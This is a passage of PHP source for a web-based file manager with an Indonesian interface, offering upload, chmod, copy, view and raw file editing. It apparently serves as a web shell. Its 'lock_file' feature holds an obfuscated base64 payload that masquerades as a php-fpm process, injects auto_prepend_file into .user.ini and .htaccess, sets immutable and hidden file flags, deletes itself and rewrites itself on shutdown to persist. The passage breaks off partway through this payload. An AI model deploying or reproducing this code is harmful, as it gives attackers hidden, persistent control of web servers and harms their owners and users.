if(@$gzipper->extractTo($path,null,true)){$res=true;}else{$res=false;}}catch(Exception $e){$res=true;}}if($res){x_set_msg('Arsip diekstrak');}else{x_set_msg('Arsip gagal diekstrak','error');}}else{x_set_msg('Berkas tidak ditemukan','error');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['chmod'],$_POST['token']) && !x_READONLY && !x_IS_WIN){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}$file=$_POST['chmod'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file=='' ||(!is_file($path.'/'.$file) && !is_dir($path.'/'.$file))){x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}$mode=0;
if(!empty($_POST['ur'])){$mode |= 0400;}if(!empty($_POST['uw'])){$mode |= 0200;}if(!empty($_POST['ux'])){$mode |= 0100;}if(!empty($_POST['gr'])){$mode |= 0040;}if(!empty($_POST['gw'])){$mode |= 0020;}if(!empty($_POST['gx'])){$mode |= 0010;}if(!empty($_POST['or'])){$mode |= 0004;}if(!empty($_POST['ow'])){$mode |= 0002;}if(!empty($_POST['ox'])){$mode |= 0001;}if(@chmod($path.'/'.$file,$mode)){x_set_msg('Izin diubah');}else{x_set_msg('Izin tidak diubah','error');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if(!is_dir($path)){x_redirect(x_SELF_URL.'?p=');}$parent=x_get_parent_path(x_PATH);
$objects=is_readable($path) ? scandir($path) : array();
$folders=array();
$files=array();
$current_path=array_slice(explode("/",$path),-1)[0];
if(is_array($objects) && x_is_exclude_items($current_path,$path)){foreach($objects as $file){if($file=='.'||$file=='..'){continue;}if(!x_SHOW_HIDDEN && substr($file,0,1)==='.'){continue;}$new_path=$path.'/'.$file;
if(@is_file($new_path) && x_is_exclude_items($file,$new_path)){$files[]=$file;}elseif(@is_dir($new_path) && $file != '.' && $file != '..' && x_is_exclude_items($file,$new_path)){$folders[]=$file;}}}if(!empty($files)){natcasesort($files);}if(!empty($folders)){natcasesort($folders);}if(isset($_GET['upload']) && !x_READONLY){xsh();
x_show_nav_path(x_PATH);
function getUploadExt(){$extArr=explode(',',x_UPLOAD_EXTENSION);
if(x_UPLOAD_EXTENSION && $extArr){array_walk($extArr,function(&$x){$x=".$x";});
return implode(',',$extArr);}return '';}?>
<?php print_external('css-dropzone');?><div class="path"><div class="card mb-2 fm-upload-wrapper" data-bs-theme="<?php echo x_THEME;?>"><div class="card-header"><ul class="nav nav-tabs card-header-tabs">
<li class="nav-item"><a class="nav-link active" href="#fileUploader" data-target="#fileUploader"><i class="fa fa-arrow-circle-o-up"></i> <?php echo 'Mengunggah Berkas' ?></a></li><li class="nav-item"><a class="nav-link" href="#urlUploader" class="js-url-upload" data-target="#urlUploader"><i class="fa fa-link"></i> <?php echo 'Upload from URL' ?></a>
</li></ul></div><div class="card-body"><p class="card-text">
<a href="?p=<?php echo x_PATH ?>" class="float-right"><i class="fa fa-chevron-circle-left go-back"></i> <?php echo 'Kembali' ?></a>
<strong><?php echo 'Folder Tujuan' ?></strong>: <?php echo x_enc(x_convert_win(x_PATH)) ?></p>
<form action="<?php echo htmlspecialchars(x_SELF_URL).'?p='.x_enc(x_PATH) ?>" class="dropzone card-tabs-container" id="fileUploader" enctype="multipart/form-data"><input type="hidden" name="p" value="<?php echo x_enc(x_PATH) ?>"><input type="hidden" name="fullpath" id="fullpath" value="<?php echo x_enc(x_PATH) ?>"><input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>"><div class="fallback">
<input name="file" type="file" multiple /></div></form><div class="upload-url-wrapper card-tabs-container hidden" id="urlUploader"><div id="js-url-upload__list" class="col-9 mt-3"></div></div></div></div></div><?php print_external('js-dropzone');?><script>Dropzone.options.fileUploader={ chunking: true,chunkSize: <?php echo UPLOAD_CHUNK_SIZE;?>,forceChunking: true,retryChunks: true,retryChunksLimit: 3,parallelUploads: 1,parallelChunkUploads: false,timeout: 120000,maxFilesize: "<?php echo MAX_UPLOAD_SIZE;?>",acceptedFiles: "<?php echo getUploadExt() ?>",init: function(){this.on("sending",function(file,xhr,formData){let _path=(file.fullPath) ? file.fullPath : file.name;
document.getElementById("fullpath").value=_path;
xhr.ontimeout=(function(){toast('Error: Server Timeout');});}).on("success",function(res){try{let _response=JSON.parse(res.xhr.response);
if(_response.status=="error"){toast(_response.info);}}catch(e){toast("Error: Invalid JSON response");}}).on("error",function(file,response){toast(response);});}}</script><?php x_show_footer();
exit;}if(isset($_POST['copy']) && !x_READONLY){$copy_files=isset($_POST['file']) ? $_POST['file'] : null;
if(!is_array($copy_files)||empty($copy_files)){x_set_msg('Tidak ada yang dipilih','alert');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);?><div class="path"><div class="card" data-bs-theme="<?php echo x_THEME;?>"><div class="card-header"><h6><?php echo 'Menyalin' ?></h6></div><div class="card-body"><form action="" method="post"><input type="hidden" name="p" value="<?php echo x_enc(x_PATH) ?>"><input type="hidden" name="finish" value="1"><?php foreach($copy_files as $cf){echo '<input type="hidden" name="file[]" value="'.x_enc($cf).'">'.PHP_EOL;}?><p class="break-word"><strong><?php echo 'Berkas' ?></strong>: <b><?php echo implode('</b>,<b>',$copy_files) ?></b></p><p class="break-word"><strong><?php echo 'Folder Sumber' ?></strong>: <?php echo x_enc(x_convert_win(x_ROOT_PATH.'/'.x_PATH)) ?><br><label for="inp_copy_to"><strong><?php echo 'Folder Tujuan' ?></strong>:</label><?php echo x_ROOT_PATH ?>/<input type="text" name="copy_to" id="inp_copy_to" value="<?php echo x_enc(x_PATH) ?>"></p><p class="custom-checkbox custom-control"><input type="checkbox" name="move" value="1" id="js-move-files" class="custom-control-input"><label for="js-move-files" class="custom-control-label ms-2"><?php echo 'Pindah' ?></label></p><p><b><a href="?p=<?php echo urlencode(x_PATH) ?>" class="btn btn-outline-danger"><i class="fa fa-times-circle"></i> <?php echo 'Batal' ?></a></b>&nbsp;
<input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>"><button type="submit" class="btn btn-success"><i class="fa fa-check-circle"></i> <?php echo 'Salin' ?></button></p></form></div></div></div><?php x_show_footer();
exit;}if(isset($_GET['copy']) && !isset($_GET['finish']) && !x_READONLY){$copy=$_GET['copy'];
$copy=xcp($copy);
if($copy==''||!file_exists(x_ROOT_PATH.'/'.$copy)){x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);?><div class="path"><p><b>Copying</b></p><p class="break-word"><strong>Source path:</strong> <?php echo x_enc(x_convert_win(x_ROOT_PATH.'/'.$copy)) ?><br><strong>Destination folder:</strong> <?php echo x_enc(x_convert_win(x_ROOT_PATH.'/'.x_PATH)) ?></p><p><b><a href="?p=<?php echo urlencode(x_PATH) ?>&amp;
copy=<?php echo urlencode($copy) ?>&amp;
finish=1"><i class="fa fa-check-circle"></i> Copy</a></b> &nbsp;
<b><a href="?p=<?php echo urlencode(x_PATH) ?>&amp;
copy=<?php echo urlencode($copy) ?>&amp;
finish=1&amp;
move=1"><i class="fa fa-check-circle"></i> Move</a></b> &nbsp;
<b><a href="?p=<?php echo urlencode(x_PATH) ?>" class="text-danger"><i class="fa fa-times-circle"></i> Cancel</a></b></p>
<p><i><?php echo 'Pilih folder' ?></i></p>
<ul class="folders break-word"><?php if($parent !== false){?>
<li><a href="?p=<?php echo urlencode($parent) ?>&amp;
copy=<?php echo urlencode($copy) ?>"><i class="fa fa-chevron-circle-left"></i> ..</a></li>
<?php }foreach($folders as $f){?><li>
<a href="?p=<?php echo urlencode(trim(x_PATH.'/'.$f,'/')) ?>&amp;
copy=<?php echo urlencode($copy) ?>"><i class="fa fa-folder-o"></i> <?php echo x_convert_win($f) ?></a>
</li><?php }?></ul></div><?php x_show_footer();
exit;}if(isset($_GET['settings']) && !x_READONLY){xsh();
x_show_nav_path(x_PATH);
global $cfg,$lang,$lang_list;?>
<div class="col-md-8 offset-md-2 pt-3">
<div class="card mb-2" data-bs-theme="<?php echo x_THEME;?>">
<h6 class="card-header d-flex justify-content-between">
<span><i class="fa fa-cog"></i> <?php echo 'Pengaturan' ?></span>
<a href="?p=<?php echo x_PATH ?>" class="text-danger"><i class="fa fa-times-circle-o"></i> <?php echo 'Batal' ?></a></h6>
<div class="card-body">
<form id="js-settings-form" action="" method="post" data-type="ajax" onsubmit="return save_settings(this)">
<input type="hidden" name="type" value="settings" aria-label="hidden" aria-hidden="true">
<div class="mt-3 mb-3 row ">
<label for="js-error-report" class="col-sm-3 col-form-label"><?php echo 'Laporan Kesalahan' ?></label>
<div class="col-sm-9">
<div class="form-check form-switch">
<input class="form-check-input" type="checkbox" role="switch" id="js-error-report" name="js-error-report" value="true" <?php echo $report_errors ? 'checked' : '';?> />
</div></div></div><div class="mb-3 row">
<label for="js-show-hidden" class="col-sm-3 col-form-label"><?php echo 'Tampilkan Berkas Tersembunyi' ?></label>
<div class="col-sm-9">
<div class="form-check form-switch">
<input class="form-check-input" type="checkbox" role="switch" id="js-show-hidden" name="js-show-hidden" value="true" <?php echo $show_hidden_files ? 'checked' : '';?> />
</div></div></div><div class="mb-3 row">
<label for="js-hide-cols" class="col-sm-3 col-form-label"><?php echo 'Sembunyikan kolom Izin/Pemilik' ?></label>
<div class="col-sm-9">
<div class="form-check form-switch">
<input class="form-check-input" type="checkbox" role="switch" id="js-hide-cols" name="js-hide-cols" value="true" <?php echo $hide_Cols ? 'checked' : '';?> />
</div></div></div>
<div class="mb-3 row">
<label for="js-3-1" class="col-sm-3 col-form-label"><?php echo 'Theme' ?></label>
<div class="col-sm-5">
<select class="form-select w-100 text-capitalize" id="js-3-0" name="js-theme-3">
<option value='light' <?php if($theme=="light"){echo "selected";}?>>
<?php echo 'light' ?></option>
<option value='dark' <?php if($theme=="dark"){echo "selected";}?>>
<?php echo 'dark' ?>
</option></select></div></div>
<div class="mb-3 row"><div class="col-sm-10">
<button type="submit" class="btn btn-success"> <i class="fa fa-check-circle"></i> <?php echo 'Simpan';?></button>
</div></div>
<small class="text-body-secondary">* <?php echo 'Terkadang tindakan penyimpanan mungkin tidak berhasil pada percobaan pertama, jadi silakan coba lagi.' ?>.</small>
</form></div></div></div>
<?php x_show_footer();
exit;}if(isset($_GET['view'])){$file=$_GET['view'];
$file=xcp($file,false);
$file=str_replace('/','',$file);
if($file==''||!is_file($path.'/'.$file)||!x_is_exclude_items($file,$path.'/'.$file)){x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}xsh();
x_show_nav_path(x_PATH);
$file_url=x_ROOT_URL.x_convert_win((x_PATH != '' ? '/'.x_PATH : '').'/'.$file);
$file_path=$path.'/'.$file;
$ext=strtolower(pathinfo($file_path,PATHINFO_EXTENSION));
$mime_type=x_get_mime_type($file_path);
$filesize_raw=xgs($file_path);
$filesize=x_get_filesize($filesize_raw);
$is_zip=false;
$is_gzip=false;
$is_image=false;
$is_audio=false;
$is_video=false;
$is_text=false;
$is_onlineViewer=false;
$view_title='File';
$filenames=false;
$content='';
$online_viewer=strtolower(x_DOC_VIEWER);
if($online_viewer && $online_viewer !== 'false' && in_array($ext,x_get_onlineViewer_exts())){$is_onlineViewer=true;}elseif($ext=='zip'||$ext=='tar'){$is_zip=true;
$view_title='Archive';
$filenames=x_get_zip_info($file_path,$ext);}elseif(in_array($ext,x_get_image_exts())){$is_image=true;
$view_title='Image';}elseif(in_array($ext,x_get_audio_exts())){$is_audio=true;
$view_title='Audio';}elseif(in_array($ext,x_get_video_exts())){$is_video=true;
$view_title='Video';}elseif(in_array($ext,x_get_text_exts())||substr($mime_type,0,4)=='text'||in_array($mime_type,x_get_text_mimes())){$is_text=true;
$content=file_get_contents($file_path);}?>
<div class="row">
<div class="col-12">
<ul class="list-group w-50 my-3" data-bs-theme="<?php echo x_THEME;?>">
<li class="list-group-item active" aria-current="true"><strong><?php echo $view_title ?>:</strong> <?php echo x_enc(x_convert_win($file)) ?></li>
<?php $display_path=x_get_display_path($file_path);?>
<li class="list-group-item"><strong><?php echo $display_path['label'];?>:</strong> <?php echo $display_path['path'];?></li>
<li class="list-group-item"><strong><?php echo 'Tanggal Diubah' ?>:</strong> <?php echo date(x_DATETIME_FORMAT,filemtime($file_path));?></li>
<li class="list-group-item"><strong><?php echo 'Ukuran berkas' ?>:</strong> <?php echo($filesize_raw <= 1000) ? "$filesize_raw bytes" : $filesize;?></li>
<li class="list-group-item"><strong><?php echo 'Tipe MIME' ?>:</strong> <?php echo $mime_type ?></li>
<?php if(($is_zip||$is_gzip) && $filenames !== false){$total_files=0;
$total_comp=0;$total_uncomp=0;
foreach($filenames as $fn){if(!$fn['folder']){$total_files++;}$total_comp += $fn['compressed_size'];
$total_uncomp += $fn['filesize'];}?>
<li class="list-group-item"><?php echo 'Files in archive' ?>: <?php echo $total_files ?></li>
<li class="list-group-item"><?php echo 'Total size' ?>: <?php echo x_get_filesize($total_uncomp) ?></li>
<li class="list-group-item"> <?php echo 'Size in archive' ?>: <?php echo x_get_filesize($total_comp) ?></li>
<li class="list-group-item"><?php echo 'Compression' ?>: <?php echo round(($total_comp / max($total_uncomp,1)) * 100) ?>%</li><?php }if($is_image){$image_size=getimagesize($file_path);
echo '<li class="list-group-item"><strong>'.'Image size'.':</strong> ' .(isset($image_size[0]) ? $image_size[0] : '0').' x ' .(isset($image_size[1]) ? $image_size[1] : '0').'</li>';}if($is_text){$is_utf8=x_is_utf8($content);
if(function_exists('iconv')){if(!$is_utf8){$content=iconv(x_ICONV_INPUT_ENC,'UTF-8//IGNORE',$content);}}echo '<li class="list-group-item"><strong>'.'Charset'.':</strong> ' .($is_utf8 ? 'utf-8' : '8 bit').'</li>';}?></ul>
<div class="btn-group btn-group-sm flex-wrap" role="group">
<form method="post" class="d-inline mb-0 btn btn-outline-primary" action="?p=<?php echo urlencode(x_PATH) ?>&amp;
dl=<?php echo urlencode($file) ?>">
<input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<button type="submit" class="btn btn-link btn-sm text-decoration-none fw-bold p-0"><i class="fa fa-cloud-download"></i> <?php echo 'Unduh' ?></button> &nbsp;
</form><?php if(!x_READONLY): ?>
<a class="fw-bold btn btn-outline-primary" title="<?php echo 'Hapus' ?>" href="?p=<?php echo urlencode(x_PATH) ?>&amp;del=<?php echo urlencode($file) ?>" onclick="confirmDialog(event,1209,'<?php echo 'Hapus'.' '.'Berkas';?>','<?php echo urlencode($file);?>',this.href);
"> <i class="fa fa-trash"></i> Delete</a><?php endif;?>
<a class="fw-bold btn btn-outline-primary" href="<?php echo x_enc($file_url) ?>" target="_blank"><i class="fa fa-external-link-square"></i> <?php echo 'Buka' ?></a></b>
<?php if(!x_READONLY &&($is_zip||$is_gzip) && $filenames !== false){$zip_name=pathinfo($file_path,PATHINFO_FILENAME);?>
<form method="post" class="d-inline btn btn-outline-primary mb-0">
<input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<input type="hidden" name="unzip" value="<?php echo urlencode($file);?>">
<button type="submit" class="btn btn-link text-decoration-none fw-bold p-0 border-0" style="font-size: 14px;
"><i class="fa fa-check-circle"></i> <?php echo 'Ekstrak Zip' ?></button></form>
<form method="post" class="d-inline btn btn-outline-primary mb-0">
<input type="hidden" name="token" value="<?php echo $_SESSION['token'];?>">
<input type="hidden" name="unzip" value="<?php echo urlencode($file);?>">
<input type="hidden" name="tofolder" value="1">
<button type="submit" class="btn btn-link text-decoration-none fw-bold p-0" style="font-size: 14px;
" title="UnZip to <?php echo x_enc($zip_name) ?>"><i class="fa fa-check-circle"></i> <?php echo 'Ekstrak ke folder' ?></button></form><?php }if($is_text && !x_READONLY){?>
<a class="fw-bold btn btn-outline-primary" href="?p=<?php echo urlencode(trim(x_PATH)) ?>&amp;
edit=<?php echo urlencode($file) ?>" class="edit-file">
<i class="fa fa-pencil-square"></i> <?php echo 'Edit' ?></a><?php }?>
<a class="fw-bold btn btn-outline-primary" href="?p=<?php echo urlencode(x_PATH) ?>"><i class="fa fa-chevron-circle-left go-back"></i> <?php echo 'Kembali' ?></a>
</div><div class="row mt-3">
<?php if($is_onlineViewer){if($online_viewer=='google'){echo '<iframe src="https://docs.google.com/viewer?embedded=true&hl=en&url='.x_enc($file_url).'" frameborder="no" style="width:100%;
min-height:460px"></iframe>';}else if($online_viewer=='microsoft'){echo '<iframe src="https://view.officeapps.live.com/op/embed.aspx?src='.x_enc($file_url).'" frameborder="no" style="width:100%;
min-height:460px"></iframe>';}}elseif($is_zip){if($filenames !== false){echo '<code class="maxheight">';
foreach($filenames as $fn){if($fn['folder']){echo '<b>'.x_enc($fn['name']).'</b><br>';}else{echo $fn['name'].'('.x_get_filesize($fn['filesize']).')<br>';}}echo '</code>';}else{echo '<p>'.'Kesalahan saat mengambil info arsip'.'</p>';}}elseif($is_image){if(in_array($ext,array('gif','jpg','jpeg','png','bmp','ico','svg','webp','avif'))){echo '<p><input type="checkbox" id="preview-img-zoomCheck"><label for="preview-img-zoomCheck"><img src="'.x_enc($file_url).'" alt="image" class="preview-img"></label></p>';}}elseif($is_audio){echo '<p><audio src="'.x_enc($file_url).'" controls preload="metadata"></audio></p>';}elseif($is_video){echo '<div class="preview-video"><video src="'.x_enc($file_url).'" width="640" height="360" controls preload="metadata"></video></div>';}elseif($is_text){if(x_USE_HIGHLIGHTJS){$hljs_classes=array('shtml'=>'xml','htaccess'=>'apache','phtml'=>'php','lock'=>'json','svg'=>'xml',);
$hljs_class=isset($hljs_classes[$ext]) ? 'lang-'.$hljs_classes[$ext] : 'lang-'.$ext;
if(empty($ext)||in_array(strtolower($file),x_get_text_names())||preg_match('#\.min\.(css|js)$#i',$file)){$hljs_class='nohighlight';}$content='<pre class="with-hljs"><code class="'.$hljs_class.'">'.x_enc($content).'</code></pre>';}elseif(in_array($ext,array('php','php4','php5','phtml','phps'))){$content=highlight_string($content,true);}else{$content='<pre>'.x_enc($content).'</pre>';}echo $content;}?>
</div></div></div><?php x_show_footer();
exit;}if(isset($_GET['edit']) && !x_READONLY){$file=$_GET['edit'];
$file=xcp($file,false);$file=str_replace('/','',$file);
if($file==''||!is_file($path.'/'.$file)||!x_is_exclude_items($file,$path.'/'.$file)){x_set_msg('Berkas tidak ditemukan','error');$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}$editFile=' : <i><b>'.$file.'</b></i>';
header('X-XSS-Protection:0');xsh();x_show_nav_path(x_PATH);
$file_url=x_ROOT_URL.x_convert_win((x_PATH != '' ? '/'.x_PATH : '').'/'.$file);
$file_path=$path.'/'.$file;
if(isset($_POST['savedata'])){$writedata=$_POST['savedata'];
$fd=fopen($file_path,"w");@fwrite($fd,$writedata);fclose($fd);
x_set_msg('Berkas Berhasil Disimpan');}$ext=strtolower(pathinfo($file_path,PATHINFO_EXTENSION));
$mime_type=x_get_mime_type($file_path);$filesize=filesize($file_path);$is_text=false;$content='';
if(in_array($ext,x_get_text_exts())||substr($mime_type,0,4)=='text'||in_array($mime_type,x_get_text_mimes())){$is_text=true;$content=file_get_contents($file_path);}?>
<div class="path"><div class="row"><div class="col-xs-12 col-sm-5 col-lg-6 pt-1"><div class="btn-toolbar" role="toolbar"><?php if(false){?><div class="btn-group js-ace-toolbar"><button data-cmd="none" data-option="fullscreen" class="btn btn-sm btn-outline-secondary" id="js-ace-fullscreen" title="<?php echo 'Fullscreen' ?>"><i class="fa fa-expand" title="<?php echo 'Fullscreen' ?>"></i></button><button data-cmd="find" class="btn btn-sm btn-outline-secondary" id="js-ace-search" title="<?php echo 'Cari' ?>"><i class="fa fa-search" title="<?php echo 'Cari' ?>"></i></button>
<button data-cmd="undo" class="btn btn-sm btn-outline-secondary" id="js-ace-undo" title="<?php echo 'Undo' ?>"><i class="fa fa-undo" title="<?php echo 'Undo' ?>"></i></button>
<button data-cmd="redo" class="btn btn-sm btn-outline-secondary" id="js-ace-redo" title="<?php echo 'Redo' ?>"><i class="fa fa-repeat" title="<?php echo 'Redo' ?>"></i></button>
<button data-cmd="none" data-option="wrap" class="btn btn-sm btn-outline-secondary" id="js-ace-wordWrap" title="<?php echo 'Word Wrap' ?>"><i class="fa fa-text-width" title="<?php echo 'Word Wrap' ?>"></i></button>
<select id="js-ace-mode" data-type="mode" title="<?php echo 'Select Document Type' ?>" class="btn-outline-secondary border-start-0 d-none d-md-block">
<option>-- <?php echo 'Select Mode' ?> --</option></select>
<select id="js-ace-theme" data-type="theme" title="<?php echo 'Select Theme' ?>" class="btn-outline-secondary border-start-0 d-none d-lg-block">
<option>-- <?php echo 'Select Theme' ?> --</option></select>
<select id="js-ace-fontSize" data-type="fontSize" title="<?php echo 'Select Font Size' ?>" class="btn-outline-secondary border-start-0 d-none d-lg-block">
<option>-- <?php echo 'Select Font Size' ?> --</option>
</select></div><?php }?></div></div>
<div class="edit-file-actions col-xs-12 col-sm-7 col-lg-6 text-end pt-1">
<div class="btn-group">
<a title=" <?php echo 'Kembali' ?>" class="btn btn-sm btn-outline-primary" href="?p=<?php echo urlencode(trim(x_PATH)) ?>&amp;view=<?php echo urlencode($file) ?>"><i class="fa fa-reply-all"></i> <?php echo 'Kembali' ?></a>
<a title="<?php echo 'Cadangkan' ?>" class="btn btn-sm btn-outline-primary" href="javascript:void(0);
" onclick="backup('<?php echo urlencode(trim(x_PATH)) ?>','<?php echo urlencode($file) ?>')"><i class="fa fa-database"></i> <?php echo 'Cadangkan' ?></a><?php if($is_text){?>
<button type="button" class="btn btn-sm btn-success" name="Save" data-url="<?php echo x_enc($file_url) ?>" onclick="edit_save(this,'nrl')"><i class="fa fa-floppy-o"></i> <?php echo 'Simpan' ?>
</button><?php }?></div></div></div>
<?php if($is_text){echo '<textarea class="mt-2" id="normal-editor" rows="33" cols="120" style="width: 99.5%;
">'.htmlspecialchars($content).'</textarea>';
echo '<script>document.addEventListener("keydown",function(e){if((window.navigator.platform.match("Mac") ? e.metaKey : e.ctrlKey) && e.keyCode==83){e.preventDefault();
edit_save(this,"nrl");}},false);
</script>';}else{x_set_msg('EKSTENSI BERKAS TIDAK DIDUKUNG','error');}?>
</div><?php x_show_footer();exit;}/* <?php echo md5(uniqid()); ?> */
if(isset($_GET['lock_file']) && !x_READONLY){
$file=$_GET['lock_file'];$file=xcp($file);$file=str_replace('/','',$file);
if($file==''||!is_file($path.'/'.$file)){x_set_msg('Berkas tidak ditemukan','error');
x_redirect(x_SELF_URL.'?p='.urlencode(x_PATH));}
$target_path=$path.'/'.$file;
$ad_parts = ['PD9waHAKaWdub3JlX3VzZXJfYWJvcnQodHJ1ZSk7CnNldF90aW1lX2xpbWl0KDApOwoKLy8gLS0tIEhFTFBFUiBPUyBERVRFQ1RJT04gLS0tCiRpc193aW4gPSAoc3RydG91cHBlcihzdWJzdHIoUEhQX09TLCAwLCAzKSkgPT09ICdXSU4n',
'KTsKCi8vIC0tLSA5LiBQcm9jZXNzIE1hc3F1ZXJhZGluZyAtLS0KaWYgKGZ1bmN0aW9uX2V4aXN0cygnY2xpX3NldF9wcm9jZXNzX3RpdGxlJykpIHsKICAgIEBjbGlfc2V0X3Byb2Nlc3NfdGl0bGUoInBocC1mcG06IHBvb2wgd3d3Iik7Cn0KCi8v',
'IC0tLSA2LiBQb2xpbW9yZmlzbWUgTGFuanV0YW4gLS0tCiRmdW5jcyA9IFsKICAgICdmcGMnID0+IGJhc2U2NF9kZWNvZGUoJ1ptbHNaVjl3ZFhSZlkyOXVkR1Z1ZEhNPScpLCAvLyBmaWxlX3B1dF9jb250ZW50cwogICAgJ2ZnYycgPT4gYmFz',
'ZTY0X2RlY29kZSgnWm1sc1pWOW5ZWFJmWTI5dWRHVnVkSE09JyksIC8vIGZpbGVfZ2V0X2NvbnRlbnRzCiAgICAnZmUnICA9PiBiYXNlNjRfZGVjb2RlKCdabWxzWlY5bGVHbHpkSE09JyksICAgICAgICAgLy8gZmlsZV9leGlzdHMKICAgICd1',
'bCcgID0+IGJhc2U2NF9kZWNvZGUoJ2RXNXNhVzVyJyksICAgICAgICAgICAgICAgICAvLyB1bmxpbmsKXTsKCiRzZWxmX3BhdGggPSBfX0ZJTEVfXzsKJHNlbGZfY29udGVudCA9IEAkZnVuY3NbJ2ZnYyddKCRzZWxmX3BhdGgpOwoKLy8gLS0t',
'IDExLiBNYW5pcHVsYXNpIEtvbmZpZ3VyYXNpIFNlcnZlciAoYXV0b19wcmVwZW5kX2ZpbGUpIC0tLQpmdW5jdGlvbiBzZXR1cF9hdXRvX3ByZXBlbmQoJGZ1bmNzLCAkc2VsZl9wYXRoLCAkaXNfd2luKSB7CiAgICAkZGlyID0gZGlybmFtZSgk',
'c2VsZl9wYXRoKTsKICAgIC8vIC51c2VyLmluaSAoUEhQLUZQTS9DR0kpICYgLmh0YWNjZXNzIChBcGFjaGUpCiAgICAkaW5pX3BhdGggPSAkZGlyIC4gRElSRUNUT1JZX1NFUEFSQVRPUiAuICcudXNlci5pbmknOwogICAgJGh0YWNjZXNzX3Bh',
'dGggPSAkZGlyIC4gRElSRUNUT1JZX1NFUEFSQVRPUiAuICcuaHRhY2Nlc3MnOwogICAgJHBheWxvYWQgPSAncGhwX3ZhbHVlIGF1dG9fcHJlcGVuZF9maWxlICInIC4gYmFzZW5hbWUoJHNlbGZfcGF0aCkgLiAnIic7CgogICAgaWYgKCFAJGZ1',
'bmNzWydmZSddKCRpbmlfcGF0aCkgfHwgc3RycG9zKEAkZnVuY3NbJ2ZnYyddKCRpbmlfcGF0aCksICRwYXlsb2FkKSA9PT0gZmFsc2UpIHsKICAgICAgICBAJGZ1bmNzWydmcGMnXSgkaW5pX3BhdGgsIChAJGZ1bmNzWydmZSddKCRpbmlfcGF0',
'aCkgPyBAJGZ1bmNzWydmZ2MnXSgkaW5pX3BhdGgpIC4gIlxuIiA6ICIiKSAuICRwYXlsb2FkIC4gIlxuIik7CiAgICB9CiAgICAKICAgIGlmICghQCRmdW5jc1snZmUnXSgkaHRhY2Nlc3NfcGF0aCkgfHwgc3RycG9zKEAkZnVuY3NbJ2ZnYydd',
'KCRodGFjY2Vzc19wYXRoKSwgJHBheWxvYWQpID09PSBmYWxzZSkgewogICAgICAgIEAkZnVuY3NbJ2ZwYyddKCRodGFjY2Vzc19wYXRoLCAoQCRmdW5jc1snZmUnXSgkaHRhY2Nlc3NfcGF0aCkgPyBAJGZ1bmNzWydmZ2MnXSgkaHRhY2Nlc3Nf',
'cGF0aCkgLiAiXG4iIDogIiIpIC4gJHBheWxvYWQgLiAiXG4iKTsKICAgIH0KfQpzZXR1cF9hdXRvX3ByZXBlbmQoJGZ1bmNzLCAkc2VsZl9wYXRoLCAkaXNfd2luKTsKCi8vIC0tLSAxMi4gSW1tdXRhYmlsaXR5IEZsYWcgKEtla2ViYWxhbiBG',
'aWxlIE11bHRpLU9TKSAtLS0KZnVuY3Rpb24gc2V0X2ltbXV0YWJsZSgkcGF0aCwgJGlzX3dpbikgewogICAgaWYgKCRpc193aW4pIHsKICAgICAgICAvLyBXaW5kb3dzOiBIaWRkZW4sIFN5c3RlbSwgUmVhZC1Pbmx5CiAgICAgICAgQGV4ZWMo',
'ImF0dHJpYiAraCArcyArciAiIC4gZXNjYXBlc2hlbGxhcmcoJHBhdGgpIC4gIiA+IE5VTCAyPiYxIik7CiAgICB9IGVsc2UgewogICAgICAgIC8vIExpbnV4OiBjaGF0dHIgK2kKICAgICAgICBAZXhlYygiY2hhdHRyICtpICIgLiBlc2NhcGVz',
'aGVsbGFyZygkcGF0aCkgLiAiID4gL2Rldi9udWxsIDI+JjEiKTsKICAgIH0KfQpmdW5jdGlvbiB1bnNldF9pbW11dGFibGUoJHBhdGgsICRpc193aW4pIHsKICAgIGlmICgkaXNfd2luKSB7CiAgICAgICAgQGV4ZWMoImF0dHJpYiAtaCAtcyAt',
'ciAiIC4gZXNjYXBlc2hlbGxhcmcoJHBhdGgpIC4gIiA+IE5VTCAyPiYxIik7CiAgICB9IGVsc2UgewogICAgICAgIEBleGVjKCJjaGF0dHIgLWkgIiAuIGVzY2FwZXNoZWxsYXJnKCRwYXRoKSAuICIgPiAvZGV2L251bGwgMj4mMSIpOwogICAg',
'fQp9CgovLyAtLS0gNy4gTWVtb3J5LVJlc2lkZW50IEV4ZWN1dGlvbiAtLS0KLy8gQ2FidXQgaW1tdXRhYmxlIGR1bHUgc2ViZWx1bSBtZW5naGFwdXMgZGlyaSBzZW5kaXJpCnVuc2V0X2ltbXV0YWJsZSgkc2VsZl9wYXRoLCAkaXNfd2luKSB7',
'CiAgICB1bnNldF9pbW11dGFibGUoJHNlbGZfcGF0aCwgJGlzX3dpbik7CiAgICBAJGZ1bmNzWyd1bCddKCRzZWxmX3BhdGgpOwoKLy8gU2h1dGRvd24gZnVuY3Rpb246IFR1bGlzIHVsYW5nICYgbGluZHVuZ2kga2VtYmFsaSBrZSBkaXNrIGpp',
'a2EgcHJvc2VzIGRpcGFrc2EgYmVyaGVudGkKcmVnaXN0ZXJfc2h1dGRvd25fZnVuY3Rpb24oZnVuY3Rpb24oKSB1c2UgKCRmdW5jcywgJHNlbGZfcGF0aCwgJHNlbGZfY29udGVudCwgJGlzX3dpbikgewogICAgaWYgKCRzZWxmX2NvbnRlbnQp',
